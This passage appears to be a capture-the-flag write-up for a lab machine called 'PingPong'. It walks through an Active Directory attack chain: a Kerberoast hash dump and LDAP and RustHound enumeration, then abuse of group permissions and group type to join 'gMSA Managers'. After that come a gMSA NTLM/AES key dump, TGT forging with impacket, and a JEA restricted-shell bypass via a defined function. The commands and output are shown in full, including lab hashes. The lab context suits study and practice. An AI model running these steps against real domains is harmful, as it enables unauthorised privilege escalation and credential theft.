LDAP        dc2.pong.htb    389    DC2              $krb5tgs$18$svc_sql$PONG.HTB$*pong.htb\svc_sql*$b3d6354f5eeb6e1cb85cbd0d$333006af5c5d1d10441a91bddf194712bc1f2a10761068aeca6c0674fc9e5153e0e14bfe1526ebf3b460a8c1c5b44b036829f951c3e3e0889ef7f28d2d1bd98c356f5ea2872d6de3ea7c864af31c647cedb92bca8d4eb7ba9838da83de66b38d899d1b34a2b9b5518c944ba0381e6eccac8693bfe3800426cc25a10a0dd2265924ce285640d50090fe29381eaf3b05fb9ae520d9d77deaa9554ff888e89ac554ebf0dd4e0206169f7777756bda0b6834a2f9aaa1962bf04855c89fbef4b345c7f25296e434b8a831e459078f4b48596a5999921b726102aa8fb747049bd212222eb17ca4b59f1c5fc416358508a85eaa051af4fc8d1659be927883d7e648f4eda983fb158dc23f43478c472ac5700818e14a78a024745824f8e1a56f8ae995cd7cd7e38511c801e7b087d921fa50118e7aef8edd246c5de2e0d7703ec45e0db5a28a43304ca684750108c5e42616198b798b1002d944973c53a41b347d86a34449038f40d2ac82f61c97de661ac6808f4ac99b055249ebb24902b2236f1497bee7e1c3ad45342ceadf44cea3a6f260389bab6bb685434d9d311dd89701b16fb9728942006a955c2acbde8d4e8b9a9203b9762590627d33128b4bffea2e27ff2d645c65304a6303d9499200a6eb9cd3c1670a00691193ebb63d533e8c2b1d7821b43ba808a1a860161dae3d70c23598c01720b8c2f065a9ff1499e03a461bd1e834e028a916127e860daff36b4b8ec016a4619a80d2c51716f5bbb1e76abcfd8c562b4cd4ab52908c7191d19da2e1e1353087b89b48be8cba1c0e0e549a9340c8a8275703ed952212b72fa3d90a9910e9faf850cfb5c1bfc194149f867c99a2a70a57e42739693dbd9ffc10288ff9bd120537bc66e61cf4c32ad49e0866bef9fd97dca4f7336a1d3e097c8bf6ba8c34978068e888de4b1176bebab1a04ab20208bb5918b02423bd9287fb398178e830d3ae035f65ac3235f1a0255a9f8078c7fd02d524fc66ebcb006f094d6e2caaee1aeaa7c209763a42c22df78a67f37b75276cd9d1f57ad3183d885a2a0930c01de9978f1504df097d2119e7e19212e9c2e8f1d8f844a84e2d4902bae831c9a2b3f87eb18af747eb4a1c515ed7ab8edc9929a76a25378c47862213dfe53aecbdf4cdb89fdb273c4c76d7c12b9b6f136c4d9cd8caada700794894a2c84bffac6aa17d1e139a15faf9bf3924b195a9d060fb86b0c1261a5f47228a08fd7d49cb8c6f455d0fd105b38dcabe7a6fa6b1a8a2a10ee0016aa17bc8823d16deb581f1f9ea66adfb373e5bb655beca08afca737aa1962c775b2ec2a1d59bf7bc5e5ea62df536a7c257eccd29006083bd8d31f2e2378e27c77990220d587b7df850edc81fd72773db22e5b3227b683dd289b65c1e3b9a377c0e71a211a6a9aff9347d801a70b22e13a4e7afbf3823404a17d39c7af0e534ceaed75fc476d96de0a26ce19e16e07bc2e709ec2b209604bd88e9a5512be02834e3435643cd90715aed06d954b38402e9ac2d66e635dcb4ce557e42e8c6029d1a2242cb981a906397cf0fb57efcbfc210a296cb1d2dbc18a06484448debc9faea73dc43fa586becc27752ff98c4794bea77023997c409ba6cc6f9c64303777f6263a6ae615a46fc445efbd5d86453cead7a316ddabc164bbaa4c51be34f5ae4dc9e154d512a07f7a4878da91e6232e43e345be84c4fde20d48c755a12471601eca5db10dbe1eba6a4
```

which i wasnt able to crack 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ hashcat  hash_svc_Sql.txt /usr/share/wordlists/rockyou.txt
```

we can search for any other principle service in the `dc02` , we can see mssql 
```bash

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap dc2.pong.htb -u c.roberts --use-kcache --query "(sAMAccountName=*)" "servicePrincipalName"
LDAP        dc2.pong.htb    389    DC2              [*] None (name:DC2) (domain:PING.HTB) (signing:None) (channel binding:No TLS cert) (NTLM:False)
LDAP        dc2.pong.htb    389    DC2              [+] PING.HTB\c.roberts from ccache 
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=A.Pearson,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Access Control Assistance Operators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Account Operators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Administrator,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Administrators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Allowed RODC Password Replication Group,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Backup Operators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=C.Adam,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=C.Carlssen,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Cert Publishers,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Certificate Service DCOM Access,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Cloneable Domain Controllers,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Cryptographic Operators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Database Admins,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=DC2,OU=Domain Controllers,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              servicePrincipalName Dfsr-12F9A27C-BF97-4787-9364-D31B6C55EB04/DC2.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   TERMSRV/DC2
LDAP        dc2.pong.htb    389    DC2                                   TERMSRV/DC2.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   ldap/DC2.pong.htb/ForestDnsZones.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   ldap/DC2.pong.htb/DomainDnsZones.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   DNS/DC2.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   GC/DC2.pong.htb/pong.htb
LDAP        dc2.pong.htb    389    DC2                                   RestrictedKrbHost/DC2.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   RestrictedKrbHost/DC2
LDAP        dc2.pong.htb    389    DC2                                   RPC/99c63cd0-b528-4c26-82d9-f01a063008b9._msdcs.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   HOST/DC2/pong
LDAP        dc2.pong.htb    389    DC2                                   HOST/DC2.pong.htb/pong
LDAP        dc2.pong.htb    389    DC2                                   HOST/DC2
LDAP        dc2.pong.htb    389    DC2                                   HOST/DC2.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   HOST/DC2.pong.htb/pong.htb
LDAP        dc2.pong.htb    389    DC2                                   E3514235-4B06-11D1-AB04-00C04FC2DCD2/99c63cd0-b528-4c26-82d9-f01a063008b9/pong.htb
LDAP        dc2.pong.htb    389    DC2                                   ldap/DC2/pong
LDAP        dc2.pong.htb    389    DC2                                   ldap/99c63cd0-b528-4c26-82d9-f01a063008b9._msdcs.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   ldap/DC2.pong.htb/pong
LDAP        dc2.pong.htb    389    DC2                                   ldap/DC2
LDAP        dc2.pong.htb    389    DC2                                   ldap/DC2.pong.htb
LDAP        dc2.pong.htb    389    DC2                                   ldap/DC2.pong.htb/pong.htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Denied RODC Password Replication Group,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Distributed COM Users,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=DnsAdmins,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=DnsUpdateProxy,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Domain Admins,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Domain Computers,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Domain Controllers,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Domain Guests,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Domain Users,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Enterprise Admins,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Enterprise Key Admins,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Enterprise Read-only Domain Controllers,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Event Log Readers,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Group Policy Creator Owners,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Guest,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Guests,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=H.Gordon,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Hyper-V Administrators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=IIS_IUSRS,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Incoming Forest Trust Builders,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=IT Service Admins,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Key Admins,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.hatb    389    DC2              [+] Response for object: CN=krbtgt,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              servicePrincipalName kadmin/changepw
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=M.Sun,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Network Configuration Operators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=P.Reiner,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=P.Sanchez,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Performance Log Users,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Performance Monitor Users,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=PING$,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Pre-Windows 2000 Compatible Access,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Print Operators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Protected Users,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=R.Martinelli,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=R.Rupert,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=RAS and IAS Servers,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=RDS Endpoint Servers,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=RDS Management Servers,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=RDS Remote Access Servers,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Read-only Domain Controllers,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Remote Desktop Users,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Remote Management Users,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Replicator,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Schema Admins,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Server Operators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=SQLServer2005SQLBrowserUser$DC2,CN=Users,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Storage Replica Administrators,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=svc_ldap,OU=Service Accounts,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=svc_print,OU=Service Accounts,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              servicePrincipalName mssqlsvc/dc2.pong.htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Terminal Server License Servers,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Users,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Windows Authorization Access Group,CN=Builtin,DC=pong,DC=htb
LDAP        dc2.pong.htb    389    DC2              [+] Response for object: CN=Z.Zhen,CN=Users,DC=pong,DC=htb

```

also we can see the user Pong_gmsa$ allowed to read `gMSA Managers`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap dc2.pong.htb -u c.roberts --use-kcache --gmsa
LDAP        dc2.pong.htb    389    DC2              [*] None (name:DC2) (domain:PING.HTB) (signing:None) (channel binding:No TLS cert) (NTLM:False)
LDAP        dc2.pong.htb    389    DC2              [+] PING.HTB\c.roberts from ccache 
LDAP        dc2.pong.htb    389    DC2              [*] Getting GMSA Passwords
LDAP        dc2.pong.htb    389    DC2              Account: Pong_gMSA$           NTLM: <no read permissions>                PrincipalsAllowedToReadPassword: gMSA Managers
```

we can try to enumerate `DC2` by mapping with `blood-hound` after bit of playing around with bloodhoun-ce-python i couldnt map with it so i moved to rusthound and it was pretty easy to do with 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ rusthound-ce -d pong.htb -u c.roberts@ping.htb -k --ldapfqdn dc2.pong.htb -n 192.168.2.2 -z
---------------------------------------------------
Initializing RustHound-CE at 11:13:05 on 11/22/26
Version 2.5.52 powered by @g0h4n_0
---------------------------------------------------

[2026-11-22T11:13:05Z INFO  rusthound_ce::args] Verbosity level: Info
[2026-11-22T11:13:05Z INFO  rusthound_ce::args] Collection method: All
[2026-11-22T11:13:05Z INFO  rusthound_ce::args] Domain: "pong.htb"
[2026-11-22T11:13:05Z INFO  rusthound_ce::args] Username: Some("c.roberts@ping.htb")
[2026-11-22T11:13:05Z INFO  rusthound_ce::args] Output path: "./"
[2026-11-22T11:13:05Z INFO  rusthound_ce::args] Transport: Ldap
[2026-11-22T11:13:06Z INFO  rusthound_ce::transport::ldap] Connected to PONG.HTB Active Directory!
[2026-11-22T11:13:06Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-22T11:13:09Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Schema,CN=Configuration,DC=pong,DC=htb
[2026-11-22T11:13:09Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-22T11:13:11Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=pong,DC=htb
[2026-11-22T11:13:11Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-22T11:13:11Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=DomainDnsZones,DC=pong,DC=htb
[2026-11-22T11:13:11Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-22T11:13:11Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=ForestDnsZones,DC=pong,DC=htb
[2026-11-22T11:13:11Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-11-22T11:13:14Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Configuration,DC=pong,DC=htb
[2026-11-22T11:13:14Z INFO  rusthound_ce::api] Starting the Active Directory objects parsing...
[2026-11-22T11:13:14Z INFO  rusthound_ce::api] Parsing Active Directory objects finished!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::checker] Starting checker to replace some values...
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::checker] Checking and replacing some values finished!
[2026-11-22T11:13:14Z INFO  rusthound_ce::modules::session] [sessions] 0 active target(s) after expiry/enabled filter
[2026-11-22T11:13:14Z INFO  rusthound_ce::modules::session] [sessions] no password or NT hash available - not reading registry sessions on 0 host(s)
[2026-11-22T11:13:14Z INFO  rusthound_ce::modules::session] [sessions] 0 session(s) enumerated in total across 0 host(s)
[2026-11-22T11:13:14Z WARN  rusthound_ce::transport::kerberos] [krb] TGS-REP error for cifs/dc2.pong.htb: KDC error 68
[2026-11-22T11:13:14Z WARN  rusthound_ce::modules] [gpo] SYSVOL collection failed: TGS-REP: KDC error 68
[2026-11-22T11:13:14Z INFO  rusthound_ce::modules::localgroup] [localgroups] 0 active target(s) after expiry/enabled filter
[2026-11-22T11:13:14Z INFO  rusthound_ce::modules::localgroup] [localgroups] 0 edge(s) across 0 host(s)
[2026-11-22T11:13:14Z INFO  rusthound_ce::modules::webclient] [webclient] 0 active target(s) after expiry/enabled filter
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 19 users parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 64 groups parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 1 computers parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 2 ous parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 2 domains parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 3 gpos parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 75 containers parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 1 sites parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] 1 siteservers parsed!
[2026-11-22T11:13:14Z INFO  rusthound_ce::json::maker::common] .//20261122111314_pong-htb_rusthound-ce.zip created!

RustHound-CE Enumeration Completed at 11:13:14 on 11/22/26! Happy Graphing!
```

![PingPong screenshot 03](../../assets/images/pingpong-03.png)

we can add C.Roberts to `gmsa manager` group : )
i tried to edit with name but doesnt seems to work so we can use `Sid` of the c.roberts
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap dc1.ping.htb -u c.roberts --use-kcache --query "(sAMAccountName=c.roberts)" "objectSid"
LDAP        dc1.ping.htb    389    DC1              [*] None (name:DC1) (domain:PING.HTB) (signing:None) (channel binding:Never) (NTLM:False)
LDAP        dc1.ping.htb    389    DC1              [+] PING.HTB\c.roberts from ccache 
LDAP        dc1.ping.htb    389    DC1              [+] Response for object: CN=C.Roberts,CN=Users,DC=ping,DC=htb
LDAP        dc1.ping.htb    389    DC1              objectSid            S-1-5-21-750635624-2058721901-1932338391-2617
```

then we can give genricall rights to `C.roberts`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ bloodyAD --host dc2.pong.htb -d pong.htb -u 'c.roberts@ping.htb' -k add genericAll 'gMSA Managers' 'S-1-5-21-750635624-2058721901-1932338391-2617'
[+] S-1-5-21-750635624-2058721901-1932338391-2617 has now GenericAll on gMSA Managers
```

still i am not able to add the users because the group type is Global security which means the Users from the other Domains cant be added to this this group we may need to change the 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ bloodyAD --host dc2.pong.htb -d pong.htb -u 'c.roberts@ping.htb' -k get object 'gMSA Managers' --attr groupType

distinguishedName: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
groupType: -2147483646
```
> reference :- https://adminions.ca/books/active-directory-enumeration-and-exploitation/page/bloodyad#bkmrk-collect-bloodhound-d


Now we can change the group attributes to local we can add the user to `gmsa Mangaer` group

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ bloodyAD --host dc2.pong.htb -d pong.htb -u 'c.roberts@ping.htb' -k set object 'gMSA Managers' groupType -v '-2147483644'
[+] gMSA Managers's groupType has been updated
```

then we can add the `roberts` to the group
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ bloodyAD --host dc2.pong.htb -d pong.htb -u 'c.roberts@ping.htb' -k add groupMember 'gMSA Managers' 'S-1-5-21-750635624-2058721901-1932338391-2617'
[+] S-1-5-21-750635624-2058721901-1932338391-2617 added to gMSA Managers
```

Now we need to request an new TGT since we added new group membership to the user
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ certipy-ad auth -pfx c.roberts.pfx -domain ping.htb -dc-ip 10.129.104.40

Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'C.Roberts@ping.htb'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-2617'
[*] Using principal: 'c.roberts@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'c.roberts.ccache'
File 'c.roberts.ccache' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote credential cache to 'c.roberts.ccache'
[*] Trying to retrieve NT hash for 'c.roberts'
[*] Got hash for 'c.roberts@ping.htb': aad3b435b51404eeaad3b435b51404ee:2475be69d40e815588a85fd89c7a439d
```

after exporting the ticket 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=c.roberts.ccache 

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:c.roberts.ccache
Default principal: c.roberts@PING.HTB

Valid starting     Expires            Service principal
11/22/26 12:01:28  11/22/26 22:01:28  krbtgt/PING.HTB@PING.HTB
        renew until 11/23/26 12:01:20
```

we can use `--gmsa ` module from nxc to retrive the ntlm
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap dc2.pong.htb -u c.roberts --use-kcache --gmsa
LDAP        dc2.pong.htb    389    DC2              [*] None (name:DC2) (domain:PING.HTB) (signing:None) (channel binding:No TLS cert) (NTLM:False)
LDAP        dc2.pong.htb    389    DC2              [+] PING.HTB\c.roberts from ccache 
LDAP        dc2.pong.htb    389    DC2              [*] Getting GMSA Passwords
LDAP        dc2.pong.htb    389    DC2              Account: Pong_gMSA$           NTLM: 989bd748ac8dd0b71ab24edccc9fc012     PrincipalsAllowedToReadPassword: gMSA Managers
```

Lets try to request an TGT with RC4 hash we canptured,  however i am not able to generate an `TGT` ticket 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 192.168.2.2  -u 'Pong_gMSA$' -H '989bd748ac8dd0b71ab24edccc9fc012' -k --generate-tgt /home/penguin/OSCP/PingPong/Pong_gMSA
SMB         192.168.2.2     445    DC2              [*]  x64 (name:DC2) (domain:pong.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         192.168.2.2     445    DC2              [-] pong.htb\Pong_gMSA$:989bd748ac8dd0b71ab24edccc9fc012 KDC_ERR_ETYPE_NOSUPP 
```
![PingPong screenshot 04](../../assets/images/pingpong-04.png)

i have been trying for several times doesnt seems to be able to dump the aeskey from
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/gMSADumper-ng]
└─$ python3 gMSADumper-ng.py -k -d pong.htb -l dc2.pong.htb
Kerberos bind failed -> GSSError('Major (851968): Unspecified GSS failure.  Minor code may provide more information, Minor (2529638919): Server not found in Kerberos database')
[ble: exit 1]
```
after a bit searching through finally found an nxc update on  gmsa dump 

> reference :- https://github.com/Pennyw0rth/NetExec/pull/1125

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.roberts.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap dc2.pong.htb -u c.roberts --use-kcache -d ping.htb --gmsa
LDAP        dc2.pong.htb    389    DC2              [*] None (name:DC2) (domain:ping.htb) (signing:Unknown) (channel binding:No TLS cert) (NTLM:False)
LDAP        dc2.pong.htb    389    DC2              [+] ping.htb\c.roberts from ccache 
LDAP        dc2.pong.htb    389    DC2              [*] Getting GMSA Passwords
LDAP        dc2.pong.htb    389    DC2              Account: Pong_gMSA$           NTLM: 989bd748ac8dd0b71ab24edccc9fc012     PrincipalsAllowedToReadPassword: gMSA Managers
LDAP        dc2.pong.htb    389    DC2              Account: Pong_gMSA$           aes128-cts-hmac-sha1-96: 97cefa17dcaec66d9b52a97be398acf0
LDAP        dc2.pong.htb    389    DC2              Account: Pong_gMSA$           aes256-cts-hmac-sha1-96: 725f29ca3b45942c57a4e8576532f0262c55edfdce59bdcd4b411f4566ea1aa6
```
now we can request an TGT ticket using `AES` key
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ impacket-getTGT -aesKey '725f29ca3b45942c57a4e8576532f0262c55edfdce59bdcd4b411f4566ea1aa6' -dc-ip 192.168.2.2 'pong.htb/Pong_gMSA$'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in Pong_gMSA$.ccache
```
then we can verify the export was succesful
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=Pong_gMSA$.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:Pong_gMSA$.ccache
Default principal: Pong_gMSA$@PONG.HTB

Valid starting     Expires            Service principal
11/23/26 04:06:58  11/23/26 14:06:58  krbtgt/PONG.HTB@PONG.HTB
        renew until 11/24/26 04:06:57
```

also while enumerate the winrm session on the user `roberts`
```Powershell
*Evil-WinRM* PS C:\ProgramData\JEA> ls


    Directory: C:\ProgramData\JEA


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          2/5/2026   5:39 AM            477 JEA.pssc


*Evil-WinRM* PS C:\ProgramData\JEA> cat JEA.pssc
@{

# Version number of the schema used for this document
SchemaVersion = '2.0.0.0'

# ID used to uniquely identify this document
GUID = 'e26939b6-819a-496e-be9a-dfb45427c765'

# ConfigurationName = 'restricted'

# Author of this document
Author = 'Administrator'

# Session type defaults to apply for this session configuration. Can be 'RestrictedRemoteServer' (recommended), 'Empty', or 'Default'
SessionType = 'RestrictedRemoteServer'
LanguageMode = 'ConstrainedLanguage'
}
*Evil-WinRM* PS C:\ProgramData\JEA> 
```

i Found JEA (Just Enough Administration) powershell features for giving users a restricted remote shell instead of full admin access.
 while googling a bit found JEA has two end-points .pssc and .psrc file where we can see whihc cmdlets and functions are alllowed 

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ evil-winrm-py -i dc1.ping.htb -k -c restricted
          _ _            _                             
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _ 
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to 'dc1.ping.htb:5985' as 'Pong_gMSA$@PONG.HTB' using config 'restricted'
[%] JEA mode (ConstrainedLanguage): Input submitted as PowerShell script. Run 'Get-Command' to see allowed cmdlets.
evil-winrm-py PS (JEA)> $PSSenderInfo.RunAsUser
 
pong\Pong_gMSA$
evil-winrm-py PS (JEA)> Get-Command
Clear-Host
Exit-PSSession
Get-Command
Get-FormatData
Get-Help
Measure-Object
Out-Default
```

we were able to authenticate with `Pong_gMSA$` TGT : ) , I saw couple of really good blog on JEA bypass most of them is based on either extended other command 
>_reference_ - https://www.triplesec.info/slides/3c567aac7cf04f8646bf126423393434.pdf

An amazing blog : ) check it out !! but their was one-write i found from 0xdf mentioning an bypass on JEA

> _reference_ - https://0xdf.gitlab.io/2021/03/13/htb-reel2.html

if the user can set an function we would be able to run the aribitrary command in function for example ,
```Powershell
evil-winrm-py PS (JEA)> get-location
 
The term 'Get-Location' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.
evil-winrm-py PS (JEA)> function gl {get-location}; gl
C:\Users\Pong_gMSA$\Documents
